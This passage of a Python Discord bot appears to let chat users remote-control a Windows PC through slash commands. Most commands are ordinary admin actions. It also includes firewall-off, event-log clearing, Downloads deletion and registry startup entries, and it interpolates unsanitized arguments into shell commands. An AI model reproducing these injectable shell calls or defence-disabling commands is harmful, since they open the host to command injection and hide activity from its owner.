    elif action == "restart":      result = _shell(f"shutdown /r /t {args or '10'}")
    elif action == "sleep":        result = _shell("rundll32.exe powrprof.dll,SetSuspendState 0,1,0")
    elif action == "hibernate":    result = _shell("shutdown /h")
    elif action == "logoff":       result = _shell("shutdown /l")
    elif action == "cancel":       result = _shell("shutdown /a")
    elif action == "powerplans":   result = _shell("powercfg /list")
    elif action == "highperf":     result = _shell("powercfg /setactive 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c")
    elif action == "nosleep":      result = _shell("powercfg /change standby-timeout-ac 0 & powercfg /change monitor-timeout-ac 0")
    elif action == "waketimers":   result = _shell("powercfg /waketimers")
    elif action == "batteryreport":result = _shell("powercfg /batteryreport /output C:\\battery_report.html") + "\nSaved to C:\\battery_report.html"
    elif action == "battery":
        b = psutil.sensors_battery()
        result = f"Battery: {b.percent:.1f}% | {'🔌 Charging' if b.power_plugged else '🔋 On Battery'}" if b else "No battery detected."
    else: result = "Unknown action"
    await _reply(interaction, f"⚡ {action}", result)

# ================================================================
# /monitor
# ================================================================
@bot.tree.command(name="monitor", description="📊 System monitoring")
@app_commands.choices(action=[
    app_commands.Choice(name="CPU usage",              value="cpu"),
    app_commands.Choice(name="RAM usage",              value="ram"),
    app_commands.Choice(name="Disk usage",             value="disk"),
    app_commands.Choice(name="GPU info",               value="gpu"),
    app_commands.Choice(name="Top CPU processes",      value="topcpu"),
    app_commands.Choice(name="Top RAM processes",      value="topram"),
    app_commands.Choice(name="Network speed",          value="netspeed"),
    app_commands.Choice(name="Open ports",             value="ports"),
    app_commands.Choice(name="System temperatures",    value="temps"),
    app_commands.Choice(name="Uptime",                 value="uptime"),
    app_commands.Choice(name="Last boot time",         value="boottime"),
    app_commands.Choice(name="Event log errors",       value="errors"),
    app_commands.Choice(name="Running services",       value="services"),
])
async def cmd_monitor(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if action == "cpu":      result = f"CPU: {psutil.cpu_percent(interval=1)}% | Cores: {psutil.cpu_count()}"
    elif action == "ram":
        r = psutil.virtual_memory()
        result = f"RAM: {r.used//1024//1024}MB / {r.total//1024//1024}MB ({r.percent}% used)"
    elif action == "disk":
        lines = []
        for d in psutil.disk_partitions():
            try: u = psutil.disk_usage(d.mountpoint); lines.append(f"{d.device}: {u.used//1024//1024//1024}GB / {u.total//1024//1024//1024}GB ({u.percent}% used)")
            except: pass
        result = "\n".join(lines)
    elif action == "gpu":     result = _shell("wmic path win32_VideoController get name,AdapterRAM,DriverVersion /format:list")
    elif action == "topcpu":  result = _shell("powershell -Command \"Get-Process | Sort-Object CPU -Descending | Select-Object -First 15 Name,Id,CPU | Format-Table -AutoSize\"")
    elif action == "topram":  result = _shell("powershell -Command \"Get-Process | Sort-Object WorkingSet -Descending | Select-Object -First 15 Name,Id,@{N='RAM(MB)';E={[math]::Round($_.WorkingSet/1MB,1)}} | Format-Table -AutoSize\"")
    elif action == "ports":   result = _shell("netstat -ano | findstr LISTENING")
    elif action == "temps":   result = _shell("powershell -Command \"Get-WmiObject MSAcpi_ThermalZoneTemperature -Namespace root/wmi | ForEach-Object {[math]::Round($_.CurrentTemperature/10 - 273.15,1)}\"")
    elif action == "uptime":  result = _shell("powershell -Command \"(Get-Date) - (gcim Win32_OperatingSystem).LastBootUpTime\"")
    elif action == "boottime":result = f"Last boot: {datetime.datetime.fromtimestamp(psutil.boot_time()).strftime('%Y-%m-%d %H:%M:%S')}"
    elif action == "errors":  result = _shell("wevtutil qe Application /q:\"*[System[Level=2]]\" /c:10 /f:text /rd:true")
    elif action == "services":result = _shell("sc query state= running")
    elif action == "netspeed":
        s1 = psutil.net_io_counters(); await asyncio.sleep(1); s2 = psutil.net_io_counters()
        result = f"↓ {(s2.bytes_recv-s1.bytes_recv)//1024} KB/s  ↑ {(s2.bytes_sent-s1.bytes_sent)//1024} KB/s"
    else: result = "Unknown action"
    await _reply(interaction, f"📊 {action}", result)

# ================================================================
# /cleaner
# ================================================================
@bot.tree.command(name="cleaner", description="🧹 Clean up & free space")
@app_commands.choices(action=[
    app_commands.Choice(name="Clear temp files",       value="tmp"),
    app_commands.Choice(name="Empty Recycle Bin",      value="trash"),
    app_commands.Choice(name="Flush DNS cache",        value="dns"),
    app_commands.Choice(name="Clear event logs",       value="eventlogs"),
    app_commands.Choice(name="Clear clipboard",        value="clipboard"),
    app_commands.Choice(name="Clear Chrome cache",     value="chrome"),
    app_commands.Choice(name="Run Disk Cleanup",       value="diskcleanup"),
    app_commands.Choice(name="Clear recent files",     value="recent"),
    app_commands.Choice(name="Clear crash dumps",      value="crashes"),
    app_commands.Choice(name="Clear prefetch",         value="prefetch"),
    app_commands.Choice(name="Find large files",       value="largefiles"),
    app_commands.Choice(name="Clear downloads folder", value="downloads"),
])
async def cmd_cleaner(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "tmp":       result = _shell("del /q /f /s %TEMP%\\* 2>nul & del /q /f /s C:\\Windows\\Temp\\* 2>nul")
    elif action == "trash":     result = _shell("PowerShell -Command \"Clear-RecycleBin -Force\"")
    elif action == "dns":       result = _shell("ipconfig /flushdns")
    elif action == "eventlogs": result = _shell("wevtutil cl System & wevtutil cl Application")
    elif action == "clipboard": result = _shell("echo off | clip")
    elif action == "chrome":    result = _shell("del /q /f /s \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cache\\*\" 2>nul")
    elif action == "diskcleanup":result = _shell("cleanmgr /sagerun:1")
    elif action == "recent":    result = _shell("del /q /f \"%APPDATA%\\Microsoft\\Windows\\Recent\\*\" 2>nul")
    elif action == "crashes":   result = _shell("del /q /f /s \"%LOCALAPPDATA%\\CrashDumps\\*\" 2>nul")
    elif action == "prefetch":  result = _shell("del /q /f C:\\Windows\\Prefetch\\* 2>nul")
    elif action == "largefiles":result = _shell("powershell -Command \"Get-ChildItem C:\\ -Recurse -ErrorAction SilentlyContinue | Where-Object {$_.Length -gt 100MB} | Sort-Object Length -Descending | Select-Object -First 15 FullName,@{N='Size(MB)';E={[math]::Round($_.Length/1MB,1)}} | Format-Table -AutoSize\"")
    elif action == "downloads": result = _shell(f"del /q /f \"%USERPROFILE%\\Downloads\\*\" 2>nul")
    else: result = "Unknown action"
    await _reply(interaction, f"🧹 {action}", result)

# ================================================================
# /security
# ================================================================
@bot.tree.command(name="security", description="🛡️ Security & firewall")
@app_commands.choices(action=[
    app_commands.Choice(name="Firewall status",        value="fwstatus"),
    app_commands.Choice(name="Firewall on",            value="fwon"),
    app_commands.Choice(name="Firewall off",           value="fwoff"),
    app_commands.Choice(name="Block IP",               value="blockip"),
    app_commands.Choice(name="Unblock IP",             value="unblockip"),
    app_commands.Choice(name="Block website",          value="blocksite"),
    app_commands.Choice(name="Unblock website",        value="unblocksite"),
    app_commands.Choice(name="Antivirus status",       value="antivirus"),
    app_commands.Choice(name="Quick scan",             value="scan"),
    app_commands.Choice(name="Logged in users",        value="users"),
    app_commands.Choice(name="Audit log",              value="auditlog"),
    app_commands.Choice(name="UAC status",             value="uac"),
    app_commands.Choice(name="Open shares",            value="shares"),
])
async def cmd_security(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "fwstatus":  result = _shell("netsh advfirewall show allprofiles state")
    elif action == "fwon":      result = _shell("netsh advfirewall set allprofiles state on")
    elif action == "fwoff":     result = _shell("netsh advfirewall set allprofiles state off")
    elif action == "blockip":   result = _shell(f"netsh advfirewall firewall add rule name=\"Block {args}\" dir=in action=block remoteip={args}")
    elif action == "unblockip": result = _shell(f"netsh advfirewall firewall delete rule name=\"Block {args}\"")
    elif action == "antivirus": result = _shell("powershell -Command \"Get-MpComputerStatus | Select-Object AntivirusEnabled,RealTimeProtectionEnabled,AntivirusSignatureLastUpdated | Format-List\"")
    elif action == "scan":      result = _shell("powershell -Command \"Start-MpScan -ScanType QuickScan\"")
    elif action == "users":     result = _shell("query user")
    elif action == "auditlog":  result = _shell("wevtutil qe Security /c:15 /f:text /rd:true")
    elif action == "uac":       result = _shell("reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA")
    elif action == "shares":    result = _shell("net share")
    elif action == "blocksite":
        hosts = r"C:\Windows\System32\drivers\etc\hosts"
        try:
            with open(hosts, 'a') as f: f.write(f"\n127.0.0.1 {args}\n127.0.0.1 www.{args}\n")
            result = f"Blocked: {args}"
        except Exception as ex: result = f"Error (run as admin): {ex}"
    elif action == "unblocksite":
        hosts = r"C:\Windows\System32\drivers\etc\hosts"
        try:
            with open(hosts, 'r') as f: lines = f.readlines()
            with open(hosts, 'w') as f: f.writelines(l for l in lines if args not in l)
            result = f"Unblocked: {args}"
        except Exception as ex: result = f"Error: {ex}"
    else: result = "Unknown action"
    await _reply(interaction, f"🛡️ {action}", result)

# ================================================================
# /repair
# ================================================================
@bot.tree.command(name="repair", description="🔧 Fix & repair Windows")
@app_commands.choices(action=[
    app_commands.Choice(name="SFC scan",               value="sfc"),
    app_commands.Choice(name="DISM repair",            value="dism"),
    app_commands.Choice(name="Check disk",             value="chkdsk"),
    app_commands.Choice(name="Reset network",          value="resetnet"),
    app_commands.Choice(name="Reset firewall",         value="resetfw"),
    app_commands.Choice(name="Repair Windows Store",   value="store"),
    app_commands.Choice(name="Reset Windows Update",   value="wupdate"),
    app_commands.Choice(name="Fix DNS",                value="fixdns"),
    app_commands.Choice(name="Scan for viruses",       value="scan"),
    app_commands.Choice(name="Update Defender",        value="defenderupdate"),
    app_commands.Choice(name="Rebuild search index",   value="searchindex"),
    app_commands.Choice(name="Fix permissions",        value="perms"),
])
async def cmd_repair(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "sfc":          result = _shell("sfc /scannow")
    elif action == "dism":         result = _shell("DISM /Online /Cleanup-Image /RestoreHealth")
    elif action == "chkdsk":       result = _shell(f"chkdsk {args or 'C:'} /f /r")
    elif action == "resetnet":     result = _shell("netsh winsock reset & netsh int ip reset & ipconfig /flushdns")
    elif action == "resetfw":      result = _shell("netsh advfirewall reset")
    elif action == "store":        result = _shell("wsreset.exe")
    elif action == "wupdate":      result = _shell("net stop wuauserv & ren C:\\Windows\\SoftwareDistribution SoftwareDistribution.old & net start wuauserv")
    elif action == "fixdns":       result = _shell("ipconfig /flushdns & ipconfig /registerdns")
    elif action == "scan":         result = _shell("powershell -Command \"Start-MpScan -ScanType QuickScan\"")
    elif action == "defenderupdate":result = _shell("powershell -Command \"Update-MpSignature\"")
    elif action == "searchindex":  result = _shell("net stop wsearch & net start wsearch")
    elif action == "perms":        result = _shell(f"icacls \"{args}\" /reset /T /C")
    else: result = "Unknown action"
    await _reply(interaction, f"🔧 {action}", result)

# ================================================================
# /apps
# ================================================================
@bot.tree.command(name="apps", description="📦 App management")
@app_commands.choices(action=[
    app_commands.Choice(name="Install app (winget)",   value="install"),
    app_commands.Choice(name="Uninstall app (winget)", value="uninstall"),
    app_commands.Choice(name="Update all apps",        value="updateall"),
    app_commands.Choice(name="Search winget",          value="search"),
    app_commands.Choice(name="List installed",         value="list"),
    app_commands.Choice(name="Start service",          value="svcstart"),
    app_commands.Choice(name="Stop service",           value="svcstop"),
    app_commands.Choice(name="Restart service",        value="svcrestart"),
    app_commands.Choice(name="List services",          value="svclist"),
    app_commands.Choice(name="Install pip package",    value="pip"),
    app_commands.Choice(name="Install choco package",  value="choco"),
    app_commands.Choice(name="Set file association",   value="assoc"),
])
async def cmd_apps(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "install":    result = _shell(f"winget install {args} -e --accept-source-agreements --accept-package-agreements")
    elif action == "uninstall":  result = _shell(f"winget uninstall {args} -e")
    elif action == "updateall":  result = _shell("winget upgrade --all --accept-source-agreements --accept-package-agreements")
    elif action == "search":     result = _shell(f"winget search {args}")
    elif action == "list":       result = _shell("winget list")
    elif action == "svcstart":   result = _shell(f"net start \"{args}\"")
    elif action == "svcstop":    result = _shell(f"net stop \"{args}\"")
    elif action == "svcrestart": result = _shell(f"net stop \"{args}\" & net start \"{args}\"")
    elif action == "svclist":    result = _shell("sc query state= all")
    elif action == "pip":        result = _shell(f"pip install {args}")
    elif action == "choco":      result = _shell(f"choco install {args} -y")
    elif action == "assoc":      result = _shell(f"assoc {args}")
    else: result = "Unknown action"
    await _reply(interaction, f"📦 {action}", result)

# ================================================================
# /devices
# ================================================================
@bot.tree.command(name="devices", description="🖨️ Hardware & devices")
@app_commands.choices(action=[
    app_commands.Choice(name="List drivers",           value="drivers"),
    app_commands.Choice(name="USB devices",            value="usb"),
    app_commands.Choice(name="Sound devices",          value="sound"),
    app_commands.Choice(name="Printers",               value="printers"),
    app_commands.Choice(name="Monitors",               value="monitors"),
    app_commands.Choice(name="Screen resolution",      value="resolution"),
    app_commands.Choice(name="GPU info",               value="gpu"),
    app_commands.Choice(name="CPU info",               value="cpu"),
    app_commands.Choice(name="Eject USB drive",        value="eject"),
    app_commands.Choice(name="Open Device Manager",    value="devmgr"),
    app_commands.Choice(name="Battery report",         value="battery"),
    app_commands.Choice(name="Set brightness",         value="brightness"),
])
async def cmd_devices(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "drivers":    result = _shell("driverquery /fo list")
    elif action == "usb":        result = _shell("powershell -Command \"Get-PnpDevice | Where-Object {$_.Class -eq 'USB'} | Select-Object FriendlyName,Status | Format-Table -AutoSize\"")
    elif action == "sound":      result = _shell("powershell -Command \"Get-WmiObject Win32_SoundDevice | Select-Object Name,Status | Format-Table -AutoSize\"")
    elif action == "printers":   result = _shell("wmic printer get name,status,default /format:list")
    elif action == "monitors":   result = _shell("wmic desktopmonitor get name,screenheight,screenwidth /format:list")
    elif action == "resolution": result = _shell("wmic path Win32_VideoController get CurrentHorizontalResolution,CurrentVerticalResolution /format:list")
    elif action == "gpu":        result = _shell("wmic path win32_VideoController get name,AdapterRAM,DriverVersion /format:list")
    elif action == "cpu":        result = _shell("wmic cpu get name,MaxClockSpeed,NumberOfCores,NumberOfLogicalProcessors /format:list")
    elif action == "eject":      result = _shell(f"powershell -Command \"$shell=New-Object -comObject Shell.Application; $shell.Namespace(17).ParseName('{args}:').InvokeVerb('Eject')\"")
    elif action == "devmgr":     os.system("devmgmt.msc"); result = "Device Manager opened."
    elif action == "battery":    result = _shell("powercfg /batteryreport /output C:\\battery_report.html") + "\nSaved: C:\\battery_report.html"
    elif action == "brightness": result = _shell(f"powershell -Command \"(Get-WmiObject -Namespace root/WMI -Class WmiMonitorBrightnessMethods).WmiSetBrightness(1,{args or 50})\"")
    else: result = "Unknown action"
    await _reply(interaction, f"🖨️ {action}", result)

# ================================================================
# /gaming
# ================================================================
@bot.tree.command(name="gaming", description="🎮 Gaming tools")
@app_commands.choices(action=[
    app_commands.Choice(name="Open Steam",             value="steam"),
    app_commands.Choice(name="Open Epic Games",        value="epic"),
    app_commands.Choice(name="Open Roblox",            value="roblox"),
    app_commands.Choice(name="Play Roblox game by ID", value="robloxplay"),
    app_commands.Choice(name="Open Minecraft",         value="minecraft"),
    app_commands.Choice(name="Open Fortnite",          value="fortnite"),
    app_commands.Choice(name="Open Valorant",          value="valorant"),
    app_commands.Choice(name="Open League of Legends", value="lol"),
    app_commands.Choice(name="Open R6 Siege",          value="r6"),
    app_commands.Choice(name="Open any game by name",  value="open"),
    app_commands.Choice(name="GPU info",               value="gpu"),
    app_commands.Choice(name="Enable Game Mode",       value="gamemode"),
    app_commands.Choice(name="Kill game overlays",     value="killoverlays"),
    app_commands.Choice(name="Disable Xbox services",  value="noxbox"),
    app_commands.Choice(name="Network latency test",   value="ping"),
    app_commands.Choice(name="Close background apps",  value="closebg"),
    app_commands.Choice(name="List installed games",   value="listgames"),
    app_commands.Choice(name="Steam game by ID",       value="steamplay"),
    app_commands.Choice(name="Kill game process",      value="killgame"),
    app_commands.Choice(name="Check FPS cap",          value="fpscap"),
    app_commands.Choice(name="Ubisoft Connect",        value="ubisoft"),
    app_commands.Choice(name="GOG Galaxy",             value="gog"),
    app_commands.Choice(name="EA App",                 value="ea"),
    app_commands.Choice(name="Battle.net",             value="battlenet"),
])
async def cmd_gaming(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "steam":       os.startfile("steam://open/main"); result = "Steam opened."
    elif action == "epic":        os.startfile("com.epicgames.launcher://"); result = "Epic Games opened."
    elif action == "roblox":      os.startfile("https://www.roblox.com"); result = "Roblox opened."
    elif action == "robloxplay":  os.startfile(f"roblox://placeID={args}"); result = f"Launching Roblox place {args}"
    elif action == "minecraft":   os.startfile("minecraft://"); result = "Minecraft opened."
    elif action == "fortnite":    os.startfile("com.epicgames.launcher://apps/Fortnite?action=launch"); result = "Fortnite launching..."
    elif action == "valorant":    result = _shell("start shell:AppsFolder\\RiotGamesInc.VALORANT_gu4n0ys2xyxz8!VALORANT 2>nul") or "Valorant launching..."
    elif action == "lol":         result = _shell("start shell:AppsFolder\\RiotGamesInc.LeagueofLegends_gu4n0ys2xyxz8!LeagueofLegends 2>nul") or "LoL launching..."
    elif action == "r6":          result = _shell("start uplay://launch/635/0 2>nul") or "R6 Siege launching..."
    elif action == "ubisoft":     result = _shell("start uplay://") or "Ubisoft Connect opening..."
    elif action == "gog":         result = _shell("start goggalaxy://") or "GOG Galaxy opening..."
    elif action == "ea":          result = _shell("start ea://") or "EA App opening..."
    elif action == "battlenet":   result = _shell("start battlenet://") or "Battle.net opening..."
    elif action == "steamplay":   os.startfile(f"steam://run/{args}"); result = f"Launching Steam game {args}"
    elif action == "open":
        # search windows for the game name and launch it
        result = _shell(f"powershell -Command \"Start-Process (Get-StartApps | Where-Object {{$_.Name -like '*{args}*'}} | Select-Object -First 1 -ExpandProperty AppID) -ErrorAction SilentlyContinue\"")
        if not result or "error" in result.lower():
            result = _shell(f"start {args}")
        result = f"Launching: {args}"
    elif action == "gpu":         result = _shell("wmic path win32_VideoController get name,AdapterRAM,DriverVersion /format:list")
    elif action == "gamemode":    result = _shell("powercfg /setactive 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c") + "\nHigh performance mode set."
    elif action == "killoverlays":result = _shell("taskkill /F /IM GameBar.exe /IM GameBarFTServer.exe 2>nul")
    elif action == "noxbox":      result = _shell("sc stop XblAuthManager & sc stop XblGameSave & sc stop XboxNetApiSvc & sc stop XboxGipSvc")
    elif action == "fpscap":      result = _shell("powershell -Command \"Get-ItemProperty 'HKCU:\\SOFTWARE\\Microsoft\\DirectX\\UserGpuPreferences' -ErrorAction SilentlyContinue\"")
    elif action == "ping":        result = _shell(f"ping {args or '8.8.8.8'} -n 10")
    elif action == "killgame":    result = _shell(f"taskkill /F /IM {args}")
    elif action == "listgames":   result = _shell("powershell -Command \"Get-StartApps | Where-Object {$_.Name -notmatch 'Windows|Microsoft|Settings|Edge'} | Select-Object Name | Format-Table -AutoSize\"")
    elif action == "closebg":     result = _shell("powershell -Command \"Get-Process | Where-Object {$_.MainWindowTitle -eq ''} | Where-Object {$_.Name -notmatch 'svchost|system|registry|smss|csrss|wininit|winlogon|services|lsass|fontdrvhost|dwm|python'} | Stop-Process -Force\"")
    else: result = "Unknown action"
    await _reply(interaction, f"🎮 {action}", result)

# ================================================================
# /registry
# ================================================================
@bot.tree.command(name="registry", description="🗝️ Windows Registry")
@app_commands.choices(action=[
    app_commands.Choice(name="Read value",             value="read"),
    app_commands.Choice(name="Write value",            value="write"),
    app_commands.Choice(name="Delete value",           value="delete"),
    app_commands.Choice(name="List startup entries",   value="startup"),
    app_commands.Choice(name="Add to startup",         value="addstartup"),
    app_commands.Choice(name="Remove from startup",    value="removestartup"),
    app_commands.Choice(name="Export key to file",     value="export"),
    app_commands.Choice(name="Environment variables",  value="envvars"),
])
async def cmd_registry(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if action == "read":
        p = args.split(' ', 1)
        result = _shell(f"reg query \"{p[0]}\" /v {p[1]}" if len(p)>1 else f"reg query \"{args}\"")
    elif action == "write":
        p = args.split(' ', 2)
        result = _shell(f"reg add \"{p[0]}\" /v {p[1]} /d \"{p[2]}\" /f") if len(p)>2 else "Usage: write <path> <name> <value>"
    elif action == "delete":
        p = args.split(' ', 1)
        result = _shell(f"reg delete \"{p[0]}\" /v {p[1]} /f") if len(p)>1 else "Usage: delete <path> <name>"
    elif action == "startup":    result = _shell("reg query HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run")
    elif action == "addstartup":
        p = args.split(' ', 1)
        result = _shell(f"reg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v \"{p[0]}\" /d \"{p[1]}\" /f") if len(p)>1 else "Usage: addstartup <name> <path>"
    elif action == "removestartup":result = _shell(f"reg delete HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v \"{args}\" /f")
    elif action == "export":     result = _shell(f"reg export \"{args.split()[0]}\" C:\\lyra_reg_export.reg /y") + "\nSaved to C:\\lyra_reg_export.reg"
    elif action == "envvars":    result = _shell("set")
    else: result = "Unknown action"
    await _reply(interaction, f"🗝️ {action}", result)

# ================================================================
# /tasks
# ================================================================
@bot.tree.command(name="tasks", description="📅 Scheduled tasks & time")
@app_commands.choices(action=[
    app_commands.Choice(name="List all tasks",         value="list"),
    app_commands.Choice(name="Run task now",           value="run"),
    app_commands.Choice(name="Delete task",            value="delete"),
    app_commands.Choice(name="Current time",           value="time"),
    app_commands.Choice(name="Sync system clock",      value="synctime"),
    app_commands.Choice(name="Get timezone",           value="timezone"),
    app_commands.Choice(name="Set timer (seconds)",    value="timer"),
    app_commands.Choice(name="Set alarm (HH:MM)",      value="alarm"),
])
async def cmd_tasks(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "list":     result = _shell("schtasks /query /fo list")
    elif action == "run":      result = _shell(f"schtasks /run /tn \"{args}\"")
    elif action == "delete":   result = _shell(f"schtasks /delete /tn \"{args}\" /f")
    elif action == "time":     result = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    elif action == "synctime": result = _shell("w32tm /resync /force")
    elif action == "timezone": result = _shell("tzutil /g")
    elif action == "timer":
        secs = int(args) if args.isdigit() else 60
        def _wait(): time.sleep(secs); tts_speak(f"Timer done! {secs} seconds are up.")
        threading.Thread(target=_wait, daemon=True).start()
        result = f"Timer set for {secs} seconds."
    elif action == "alarm":
        def _alarm():
            now = datetime.datetime.now()
            try:
                alarm = datetime.datetime.strptime(args, "%H:%M").replace(year=now.year, month=now.month, day=now.day)
                if alarm < now: alarm += datetime.timedelta(days=1)
                time.sleep((alarm - now).total_seconds())
                tts_speak(f"Alarm! It is {args}!")
            except: pass
        threading.Thread(target=_alarm, daemon=True).start()
        result = f"Alarm set for {args}."
    else: result = "Unknown action"
    await _reply(interaction, f"📅 {action}", result)

# =================================================================
# RUN
# =================================================================
try:
    bot.run(TOKEN)
except Exception as e:
    import ctypes
    hwnd = ctypes.windll.kernel32.GetConsoleWindow()
    if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 1)
    print(f"\n❌ ERROR: {e}")
    input("\nPress Enter to close...")
